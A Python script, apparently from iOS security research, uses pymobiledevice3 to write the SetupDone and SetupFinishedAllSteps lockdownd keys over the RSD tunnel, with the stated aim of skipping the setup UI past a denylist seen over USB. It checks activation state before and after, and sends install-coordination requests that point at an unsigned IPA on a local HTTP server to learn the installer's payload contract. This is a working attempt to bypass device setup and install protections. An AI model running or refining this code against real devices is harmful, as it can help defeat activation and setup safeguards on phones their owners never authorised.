"""Phase 7 — three tests, sequential, fresh connection each:
  A) sanity: MAD GetActivationState before/after everything else
  B) SetupDone / SetupFinishedAllSteps SetValue over the RSD endpoint
     (denylist proven only over USB classic; rsd.set_value uses the
      remote.trusted/untrusted lockdownd endpoint — parity untested)
  C) installcoordination Install (RequestType=1) schema discovery:
     well-formed version gates + candidate field names, read the NSError
     back (decoded) to learn the payload contract. Fresh conn per attempt
     (daemon cancels the connection on protocol violations).

State-changing writes limited to the two Setup keys (the UI-skip goal,
reversible via SetValue False) and Install attempts (unsigned payload will
be rejected by policy; that rejection IS the data).
Evidence: lab/logs/phase7_setupdone_install.txt
"""
from __future__ import annotations

import asyncio
import datetime as dt
import pathlib

from pymobiledevice3.lockdown import create_using_usbmux
from pymobiledevice3.remote import userspace_tunnel
from pymobiledevice3.remote.xpc_message import XpcUInt64Type
from pymobiledevice3.services.install_coordination_proxy import (
    REQUEST_TYPE_INSTALL,
    REQUEST_VERSION,
    PROTOCOL_VERSION,
    InstallCoordinationProxyService,
    _describe_error_data,
    encode_url,
)
from pymobiledevice3.services.mobile_activation import MobileActivationService

SERIAL = "00008101-001A20C201FA001E"
LOG = pathlib.Path(r"C:\Users\Xe0n0\Downloads\Compressed\skip reaserch\lab\logs\phase7_setupdone_install.txt")
lines: list[str] = []


def log(s: str) -> None:
    print(s, flush=True)
    lines.append(s)
    LOG.write_text("\n".join(lines) + "\n", encoding="utf-8")


def fmt(obj) -> str:
    if isinstance(obj, dict):
        return repr({k: obj[k] for k in list(obj)[:10]})[:600]
    return repr(obj)[:600]


async def mad_state(d) -> str:
    try:
        ma = MobileActivationService(d)
        r = await asyncio.wait_for(ma.send_command("GetActivationStateRequest", ""), timeout=10)
        return fmt(r)
    except Exception as e:  # noqa: BLE001
        return f"ERR {type(e).__name__}: {e}"


async def install_attempt(ic_svc, label: str, request: dict) -> None:
    try:
        await asyncio.wait_for(ic_svc.service.send_request(request), timeout=8)
        resp = await asyncio.wait_for(ic_svc.service.receive_response(), timeout=8)
        detail = resp.get("ErrorData")
        detail_s = _describe_error_data(detail) if isinstance(detail, bytes) else None
        log(f"  Install[{label}]: {fmt(resp)}" + (f"\n      NSError: {detail_s}" if detail_s else ""))
    except Exception as e:  # noqa: BLE001
        log(f"  Install[{label}]: {type(e).__name__}: {str(e)[:250]}")


async def main() -> int:
    log(f"phase 7 {dt.datetime.now().isoformat(timespec='seconds')}")
    d = await create_using_usbmux()

    log(f"A) sanity before: {await mad_state(d)}")

    rsd = await userspace_tunnel.establish_userspace_rsd(serial=SERIAL)
    try:
        # ---- B) Setup keys over RSD ----
        log("=== B) SetupDone/SetupFinishedAllSteps over RSD set_value ===")
        for key in ("SetupDone", "SetupFinishedAllSteps"):
            for domain in (None, "com.apple.mobile.lockdown"):
                try:
                    r = await asyncio.wait_for(
                        rsd.set_value(True, domain=domain, key=key), timeout=10
                    )
                    log(f"  set {key} domain={domain}: {fmt(r)}")
                except Exception as e:  # noqa: BLE001
                    log(f"  set {key} domain={domain}: {type(e).__name__}: {str(e)[:300]}")
                try:
                    v = await asyncio.wait_for(rsd.get_value(domain=domain, key=key), timeout=10)
                    log(f"    read back: {fmt(v)}")
                except Exception as e:  # noqa: BLE001
                    log(f"    read back: {type(e).__name__}: {str(e)[:250]}")

        # ---- C) installcoordination Install schema discovery ----
        log("=== C) installcoordination Install attempts ===")
        attempts: list[tuple[str, dict]] = [
            ("minimal", {
                "RequestVersion": XpcUInt64Type(REQUEST_VERSION),
                "ProtocolVersion": XpcUInt64Type(PROTOCOL_VERSION),
                "RequestType": XpcUInt64Type(REQUEST_TYPE_INSTALL),
                "BundleID": "com.apple.test.rsdprobe",
            }),
            ("payloadurl", {
                "RequestVersion": XpcUInt64Type(REQUEST_VERSION),
                "ProtocolVersion": XpcUInt64Type(PROTOCOL_VERSION),
                "RequestType": XpcUInt64Type(REQUEST_TYPE_INSTALL),
                "BundleID": "com.apple.test.rsdprobe",
                "PayloadURL": encode_url("http://192.168.8.166:8000/probe.ipa"),
            }),
            ("url-field", {
                "RequestVersion": XpcUInt64Type(REQUEST_VERSION),
                "ProtocolVersion": XpcUInt64Type(PROTOCOL_VERSION),
                "RequestType": XpcUInt64Type(REQUEST_TYPE_INSTALL),
                "BundleID": "com.apple.test.rsdprobe",
                "URL": encode_url("http://192.168.8.166:8000/probe.ipa"),
            }),
            ("payloadsize", {
                "RequestVersion": XpcUInt64Type(REQUEST_VERSION),
                "ProtocolVersion": XpcUInt64Type(PROTOCOL_VERSION),
                "RequestType": XpcUInt64Type(REQUEST_TYPE_INSTALL),
                "BundleID": "com.apple.test.rsdprobe",
                "PayloadSize": XpcUInt64Type(1024),
            }),
        ]
        for label, req in attempts:
            try:
                async with InstallCoordinationProxyService(rsd) as ic:
                    await install_attempt(ic, label, req)
            except Exception as e:  # noqa: BLE001
                log(f"  Install[{label}] session: {type(e).__name__}: {str(e)[:250]}")
            await asyncio.sleep(0.5)
    finally:
        for attr in ("close", "disconnect"):
            fn = getattr(rsd, attr, None)
            if callable(fn):
                try:
                    r = fn()
                    if asyncio.iscoroutine(r):
                        await r
                except Exception:
                    pass
                break

    await asyncio.sleep(2)
    log(f"A) sanity after: {await mad_state(d)}")
    log("done")
    return 0


if __name__ == "__main__":
    raise SystemExit(asyncio.run(main()))
